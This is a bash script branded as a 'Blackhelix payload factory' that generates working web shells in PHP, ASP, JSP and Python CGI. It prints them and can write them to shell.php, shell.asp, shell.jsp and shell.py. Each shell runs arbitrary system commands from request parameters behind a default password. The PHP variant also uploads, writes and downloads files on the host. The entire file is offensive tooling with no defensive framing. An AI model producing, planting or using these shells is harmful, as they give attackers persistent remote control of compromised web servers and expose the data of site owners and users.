#!/bin/bash
# Web Shell Generator

SCRIPT_DIR="$(dirname "$0")"
BANNER="
\033[1;33m  ╔══════════════════════════════════════╗
\033[1;33m  ║      WEB SHELL GENERATOR            ║
\033[1;33m  ║     BLACKHELIX PAYLOAD FACTORY        ║
\033[1;33m  ╚══════════════════════════════════════╝\033[0m
"

colors() {
    RED='\033[0;31m'
    GREEN='\033[0;32m'
    YELLOW='\033[1;33m'
    BLUE='\033[0;34m'
    NC='\033[0m'
}

generate_php_shell() {
    PASS=$1
    if [[ -z "$PASS" ]]; then PASS="blackhelix"; fi
    echo -e "${YELLOW}[*] PHP Web Shell (password: $PASS):${NC}"
    cat << 'PHPEOF'
<?php
$auth = 0;
$pass = 'PHPEOF
    echo -n "$PASS"
    cat << 'PHPEOF'
';
if ($_POST['pass'] === $pass) { $auth = 1; }
if ($_GET['pass'] === $pass) { $auth = 1; }
if ($auth === 1) {
    if (isset($_GET['cmd'])) {
        echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";
    }
    if (isset($_FILES['file'])) {
        $target = basename($_FILES['file']['name']);
        if (move_uploaded_file($_FILES['file']['tmp_name'], $target)) {
            echo "<pre>Uploaded: $target</pre>";
        }
    }
    if (isset($_GET['write']) && isset($_GET['data'])) {
        file_put_contents($_GET['write'], $_GET['data']);
        echo "<pre>Written: " . $_GET['write'] . "</pre>";
    }
    if (isset($_GET['dl'])) {
        $f = $_GET['dl'];
        if (file_exists($f)) {
            header('Content-Description: File Transfer');
            header('Content-Type: application/octet-stream');
            header('Content-Disposition: attachment; filename="'.basename($f).'"');
            readfile($f);
            exit;
        }
    }
} else {
    echo "Access denied";
}
?>
PHPEOF
    echo ""
}

generate_php_cmd() {
    PASS=$1
    if [[ -z "$PASS" ]]; then PASS="blackhelix"; fi
    echo -e "${YELLOW}[*] PHP minimal cmd shell:${NC}"
    echo "<?php system(\$_REQUEST['cmd']); ?>"
    echo ""
    echo -e "${YELLOW}[*] PHP web shell (short):${NC}"
    echo "<?php if(isset(\$_REQUEST['cmd'])){echo shell_exec(\$_REQUEST['cmd']);} ?>"
    echo ""
}

generate_asp_shell() {
    PASS=$1
    if [[ -z "$PASS" ]]; then PASS="blackhelix"; fi
    echo -e "${YELLOW}[*] ASP Web Shell (password: $PASS):${NC}"
    cat << 'ASPEOF'
<%
Dim pass
pass = "ASPEOF
    echo -n "$PASS"
    cat << 'ASPEOF'
If Request("pass") = pass Then
    If Request("cmd") <> "" Then
        Dim objShell
        Set objShell = Server.CreateObject("WScript.Shell")
        Dim strCmd
        strCmd = objShell.Exec(Request("cmd")).StdOut.ReadAll()
        Response.Write("<pre>" & strCmd & "</pre>")
        Set objShell = Nothing
    End If
Else
    Response.Write("Access denied")
End If
%>
ASPEOF
    echo ""
}

generate_jsp_shell() {
    PASS=$1
    if [[ -z "$PASS" ]]; then PASS="blackhelix"; fi
    echo -e "${YELLOW}[*] JSP Web Shell (password: $PASS):${NC}"
    cat << 'JSPEOF'
<%@ page import="java.io.*" %>
<%
String pass = "JSPEOF
    echo -n "$PASS"
    cat << 'JSPEOF'
";
String auth = request.getParameter("pass");
if (auth != null && auth.equals(pass)) {
    String cmd = request.getParameter("cmd");
    if (cmd != null) {
        Process p = Runtime.getRuntime().exec(cmd);
        BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line;
        out.println("<pre>");
        while ((line = br.readLine()) != null) {
            out.println(line);
        }
        out.println("</pre>");
        p.destroy();
    }
} else {
    out.println("Access denied");
}
%>
JSPEOF
    echo ""
}

generate_python_shell() {
    PASS=$1
    if [[ -z "$PASS" ]]; then PASS="blackhelix"; fi
    echo -e "${YELLOW}[*] Python Web Shell (password: $PASS):${NC}"
    cat << 'PYEOF'
#!/usr/bin/env python3
import cgi, subprocess, os, sys
params = cgi.FieldStorage()
passwd = "PYEOF
    echo -n "$PASS"
    cat << 'PYEOF'
auth = params.getvalue("pass")
if auth == passwd:
    cmd = params.getvalue("cmd", "")
    if cmd:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        print("Content-Type: text/html\n")
        print(f"<pre>{result.stdout}{result.stderr}</pre>")
    else:
        print("Content-Type: text/html\n")
        print("<form method='GET'>")
        print("Pass: <input name='pass' value='blackhelix'><br>")
        print("Cmd: <input name='cmd'><br>")
        print("<input type='submit'></form>")
else:
    print("Content-Type: text/html\n")
    print("Access denied")
PYEOF
    echo ""
}

generate_all() {
    PASS=$1
    echo -e "\n${GREEN}════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}  Web Shells  |  Password: $PASS${NC}"
    echo -e "${GREEN}════════════════════════════════════════════════${NC}\n"
    generate_php_shell $PASS
    echo "─────────────────────────────────────────────"
    generate_php_cmd $PASS
    echo "─────────────────────────────────────────────"
    generate_asp_shell $PASS
    echo "─────────────────────────────────────────────"
    generate_jsp_shell $PASS
    echo "─────────────────────────────────────────────"
    generate_python_shell $PASS
}

save_payload() {
    PASS=$1
    read -p $'\033[1;33m[*] Save shells to files? (y/n): \033[0m' SAVE
    if [[ "$SAVE" == "y" || "$SAVE" == "Y" ]]; then
        # PHP
        cat > "shell.php" << PHPEOF
<?php
\$auth = 0;
\$pass = '$PASS';
if (\$_POST['pass'] === \$pass) { \$auth = 1; }
if (\$_GET['pass'] === \$pass) { \$auth = 1; }
if (\$auth === 1) {
    if (isset(\$_GET['cmd'])) {
        echo "<pre>" . shell_exec(\$_GET['cmd']) . "</pre>";
    }
    if (isset(\$_FILES['file'])) {
        \$target = basename(\$_FILES['file']['name']);
        if (move_uploaded_file(\$_FILES['file']['tmp_name'], \$target)) {
            echo "<pre>Uploaded: \$target</pre>";
        }
    }
    if (isset(\$_GET['write']) && isset(\$_GET['data'])) {
        file_put_contents(\$_GET['write'], \$_GET['data']);
        echo "<pre>Written: " . \$_GET['write'] . "</pre>";
    }
    if (isset(\$_GET['dl'])) {
        \$f = \$_GET['dl'];
        if (file_exists(\$f)) {
            header('Content-Description: File Transfer');
            header('Content-Type: application/octet-stream');
            header('Content-Disposition: attachment; filename="'.basename(\$f).'"');
            readfile(\$f);
            exit;
        }
    }
} else {
    echo "Access denied";
}
?>
PHPEOF
        echo -e "${GREEN}[+] Saved: shell.php${NC}"

        # ASP
        cat > "shell.asp" << ASPEOF
<%
Dim pass
pass = "$PASS"
If Request("pass") = pass Then
    If Request("cmd") <> "" Then
        Dim objShell
        Set objShell = Server.CreateObject("WScript.Shell")
        Dim strCmd
        strCmd = objShell.Exec(Request("cmd")).StdOut.ReadAll()
        Response.Write("<pre>" & strCmd & "</pre>")
        Set objShell = Nothing
    End If
Else
    Response.Write("Access denied")
End If
%>
ASPEOF
        echo -e "${GREEN}[+] Saved: shell.asp${NC}"

        # JSP
        cat > "shell.jsp" << JSPEOF
<%@ page import="java.io.*" %>
<%
String pass = "$PASS";
String auth = request.getParameter("pass");
if (auth != null && auth.equals(pass)) {
    String cmd = request.getParameter("cmd");
    if (cmd != null) {
        Process p = Runtime.getRuntime().exec(cmd);
        BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line;
        out.println("<pre>");
        while ((line = br.readLine()) != null) {
            out.println(line);
        }
        out.println("</pre>");
        p.destroy();
    }
} else {
    out.println("Access denied");
}
%>
JSPEOF
        echo -e "${GREEN}[+] Saved: shell.jsp${NC}"

        # Python
        cat > "shell.py" << PYEOF
#!/usr/bin/env python3
import cgi, subprocess
params = cgi.FieldStorage()
passwd = "$PASS"
auth = params.getvalue("pass")
if auth == passwd:
    cmd = params.getvalue("cmd", "")
    if cmd:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        print("Content-Type: text/html\\n")
        print(f"<pre>{result.stdout}{result.stderr}</pre>")
    else:
        print("Content-Type: text/html\\n")
        print("<form method='GET'>")
        print("Pass: <input name='pass'><br>")
        print("Cmd: <input name='cmd'><br>")
        print("<input type='submit'></form>")
else:
    print("Content-Type: text/html\\n")
    print("Access denied")
PYEOF
        echo -e "${GREEN}[+] Saved: shell.py${NC}"
    fi
}

main() {
    echo -e "$BANNER"
    read -p $'\033[1;36m[*] Auth password (default: blackhelix): \033[0m' PASS
    if [[ -z "$PASS" ]]; then PASS="blackhelix"; fi
    generate_all $PASS
    save_payload $PASS
}

main
